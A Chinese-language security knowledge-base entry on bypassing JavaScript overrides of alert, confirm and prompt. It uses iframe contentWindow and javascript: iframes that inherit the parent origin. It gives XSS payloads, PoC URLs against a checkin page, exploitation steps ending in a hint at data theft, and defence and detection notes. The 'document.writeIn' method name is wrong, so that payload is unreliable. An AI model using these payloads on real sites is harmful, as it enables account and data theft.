---
id: web-generic-xss-iframe-contentwindow-native-alert-override-origin-inheritance
title: 站点用 JS 覆盖 alert/confirm/prompt 等原生函数时的绕过：空白 iframe 的 contentWindow 取回原生函数（Hash+onpageshow 长 payload / document.writeIn 短 payload），或 `<iframe src="javascript:alert(document.domain)">` 靠源继承拿同源新 DOM 执行
type: scenario
domain: web
path: web/generic/xss
technique: iframe-contentwindow-bypass-overridden-native-origin-inheritance
tags:
- web
- xss
- iframe
- origin-inheritance
- javascript-uri
- frame-injection
- function-override-bypass
- dom
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1307
  verified_at: '2026-12-15T20:04:02+08:00'
  notes: '已对照原文与截图核对：XSSObject.proxy 覆盖 alert/confirm/prompt/unescape/document.write/String.fromCharCode 且 defineProperty configurable:false（截图 06）、delete prompt 尝试（截图 07）、Hasan 长 payload（截图 08：空 iframe + body onpageshow 取 hash.slice(1) 为 top.location + #javascript 内取 iframe.contentWindow.alert）、Brute Logic 短 payload（截图 09：document.writeIn(decodeURI(location.hash)) + javascript: iframe 内 top.window.alert=this.alert）、Origin Inheritance 最小 payload <iframe src="javascript:alert(document.domain)"> 及主流浏览器版本 Firefox 66.0.3/Chrome 73.0.3683.103/IE11/Edge 44.17763.1.0 均与原文一致。affected_versions 未设（原文无版本声明、无 CVE）。'
url: /docs/web/generic/xss/web-generic-xss-iframe-contentwindow-native-alert-override-origin-inheritance/
draft: false
kb_aliases:
- 绕过被覆盖的 alert/confirm/prompt
- iframe contentWindow.alert 取回原生函数
- JavaScript 原生函数被覆盖 XSS
- Origin Inheritance 框架注入
- javascript: iframe 源继承
- Frame Injection origin inheritance
- document.writeIn(decodeURI(location.hash)) 绕过
---

## 一句话结论

有些站点在 JS 里把 `alert/confirm/prompt/unescape/document.write/String.fromCharCode` 等原生函数重写（如用 XSSObject.proxy 做包装/置空）来削弱 XSS 的弹窗与写入，使 `<svg onload=confirm(1)>` 这类 payload 不生效、`<script>delete prompt;prompt(1)</script>` 也无效。绕法是借 iframe 拿到未被覆盖的原生函数：① 注入空 `<iframe>`，用 `onpageshow` 把 top 导航到 `#javascript:...`，从 `iframe.contentWindow.alert` 取回原生 alert 再赋回 `window.alert`（Mustafa Hasan 长 payload）；Brute Logic 的短版用 `document.writeIn(decodeURI(location.hash))` 写出 `<iframe src='javascript:top.window.alert = this.alert;alert(document.domain)'>`。② 更简单的是源继承（Origin Inheritance）：`<iframe src="javascript:alert(document.domain)">` 中 javascript: 伪协议生成空白 DOM、文档 origin 继承父页面（同源），且是全新窗口无被覆盖函数，一句 frame injection payload 即可弹窗（Firefox 66 / Chrome 73 / IE11 / Edge 44 实测）。

## 原理

- **站点的“JS 防 XSS”覆盖**：页面脚本用 `XSSObject.proxy(window,'alert',...)` 等把 `alert`、`confirm`、`prompt`、`unescape`、`document.write`、`String.fromCharCode` 逐个代理/重写（`Object.defineProperty(..., {configurable:false})` 锁死），原生弹窗与写入被改成包装函数或空操作——这就是联合航空 checkin 案例里 `"><svg onload=confirm(1)>` 已注入 HTML 却不弹窗的原因。
- **删除覆盖通常无效**：`<script>delete prompt;prompt(1)</script>` 删不掉已被重定义且不可配置的 window 属性/仍被代理。
- **空白 iframe 的 contentWindow 是全新全局环境**：站点脚本没有侵入过这个新 Window，`iframe.contentWindow.alert` 仍是浏览器原生函数。因此可把原生函数取回赋给 `window.alert` 再用。
- **Hasan 长 payload**：`...?SID=<iframe></iframe><body onpageshow=top['locatio'+'n']=top['locatio'+'n'].hash.slice(1)>#javascript:var iframe=document.getElementsByTagName("iframe")[0];window.alert=iframe.contentWindow.alert;alert(document.domain);` —— 注入空 iframe 与带 `onpageshow` 的 body；页面载入后将 `top.location` 设为 `location.hash.slice(1)`（去掉 `#` 的 `javascript:...` 串，`top['locatio'+'n']` 字符串拼接规避关键词过滤），该 javascript: URL 在 top 文档上下文执行：取第一个 iframe 的 `contentWindow.alert`（原生）赋回 `window.alert` 然后 `alert(document.domain)`。
- **Brute Logic 短 payload**：`SID=";}{document.writeIn(decodeURI(location.hash))-"#<iframe src='javascript:top.window.alert = this.alert;alert(document.domain)'` —— 用 `document.writeIn(decodeURI(location.hash))` 把 hash 里的 iframe 写进文档；`<iframe src='javascript:...'>` 的脚本在子文档执行，`this.alert` 是 iframe 窗口里的原生 alert，`top.window.alert=this.alert` 恢复后用 `alert(document.domain)`。
- **源继承 Origin Inheritance**：`about:`、`javascript:`、`data:` 伪协议可生成空 DOM 页面（`window.open("about:blank")` 或赋给 iframe src）；这类文档的 origin 从父域继承、与加载 iframe 的目标网站同源（`<html><body><iframe src="javascript:alert(document.domain)"></iframe></body></html>`），因此可以访问目标页面 DOM（符合 SOP）。
- **结论 payload**：`<iframe src="javascript:alert(document.domain)"></iframe>` 生成的全新 DOM 中函数是未覆盖的原生版本且与父文档同源，能完全替代 Hasan 的冗长 payload。文章称所有主流浏览器（Firefox 66.0.3、Chrome 73.0.3683.103、IE 11、Edge 44.17763.1.0）中 iframe 调 javascript: 伪协议的 origin 都与父文档相同。

## 触发条件

- 存在 HTML 注入/框架注入点（参数未转义回显到 HTML 上下文，可注入 `<iframe ...>` 标签，如 SID 参数）。
- 站点通过覆盖 window 原生函数/字符串原型方式防 XSS（`alert`/`confirm`/`prompt`/`document.write`/`String.fromCharCode` 被重写）。
- 浏览器允许 iframe 的 `javascript:` / `about:blank` 等伪协议以父文档 origin 运行（文章列出的主流浏览器版本均成立）。

## 利用步骤

1. 确认注入点与函数覆盖：提交 `<svg onload=confirm(1)>` 无弹窗；看页面 JS 发现 alert/confirm/prompt/unescape/write/fromCharCode 被 XSSObject 之类重写。
2. 直接删除无效可试：`<script>delete prompt;prompt(1)</script>`（通常失败）。
3. 方法 A（Hasan 长 payload）：
   `?SID=<iframe></iframe><body onpageshow=top['locatio'+'n']=top['locatio'+'n'].hash.slice(1)>#javascript:var iframe=document.getElementsByTagName("iframe")[0];window.alert=iframe.contentWindow.alert;alert(document.domain);`
4. 方法 B（Brute Logic 短 payload）：
   `?SID=";}{document.writeIn(decodeURI(location.hash))-"#<iframe src='javascript:top.window.alert = this.alert;alert(document.domain)'`
5. 方法 C（源继承最简）：注入 `<iframe src="javascript:alert(document.domain)"></iframe>` —— 继承父源的新 DOM 中 alert 为原生未被覆盖。
6. 把 alert 改成窃取/同源读 DOM 等操作（新 DOM 与目标站同源）。

## PoC

```html
<!-- 方法 C：源继承最简 frame injection -->
<iframe src="javascript:alert(document.domain)"></iframe>
```

```
# 方法 A（URL 载荷）
http://target/travel/checkin/start.aspx?SID=<iframe></iframe><body onpageshow=top['locatio'+'n']=top['locatio'+'n'].hash.slice(1)>#javascript:var iframe=document.getElementsByTagName("iframe")[0];window.alert=iframe.contentWindow.alert;alert(document.domain);

# 方法 B（URL 载荷）
http://target/travel/checkin/start.aspx?SID=";}{document.writeIn(decodeURI(location.hash))-"#<iframe src='javascript:top.window.alert = this.alert;alert(document.domain)'
```

## 变体与关联

- 关联：[[web-generic-xss-frame-injection-hijacking-iframe-src-top-redirect]]（同篇文章另一半：Frame Injection / Frame Hijacking 与历史 Cross Frame Scripting）；
- 关联：[[web-generic-xss-iframe-srcdoc-user-html]]（srcdoc 用户 HTML 继承父源执行脚本，同具源继承性质）；
- 关联：[[web-generic-xss-bwapp-iframe-param-injection]]（iframe 参数属性注入）；
- 变体：`about:blank`/`data:`/`srcdoc` 的源继承、`window.open('javascript:...')`；CSP 开启 script-src 禁 inline 时 javascript: URL 会被拦，需换其它 CSP 绕过；防覆盖应走服务端编码而不是 JS 覆盖原生函数。

## 检测与防御

- 防御：输出按上下文编码；靠 CSP 而不是 JS 覆盖函数（`script-src` 无 `unsafe-inline` 时 javascript: 伪协议/内联脚本被拦；`frame-src`/`child-src` 设 'none' 或白名单可阻断注入 iframe/srcdoc）；iframe 加 `sandbox`。
- 检测：请求参数出现 `<iframe`、`javascript:`、`onpageshow=`、`document.writeIn(decodeURI(location.hash))` 等特征；页面存在对 `window.alert`/`document.write`/`String.fromCharCode` 的重写（说明站点在依赖不牢靠的客户端防护）。
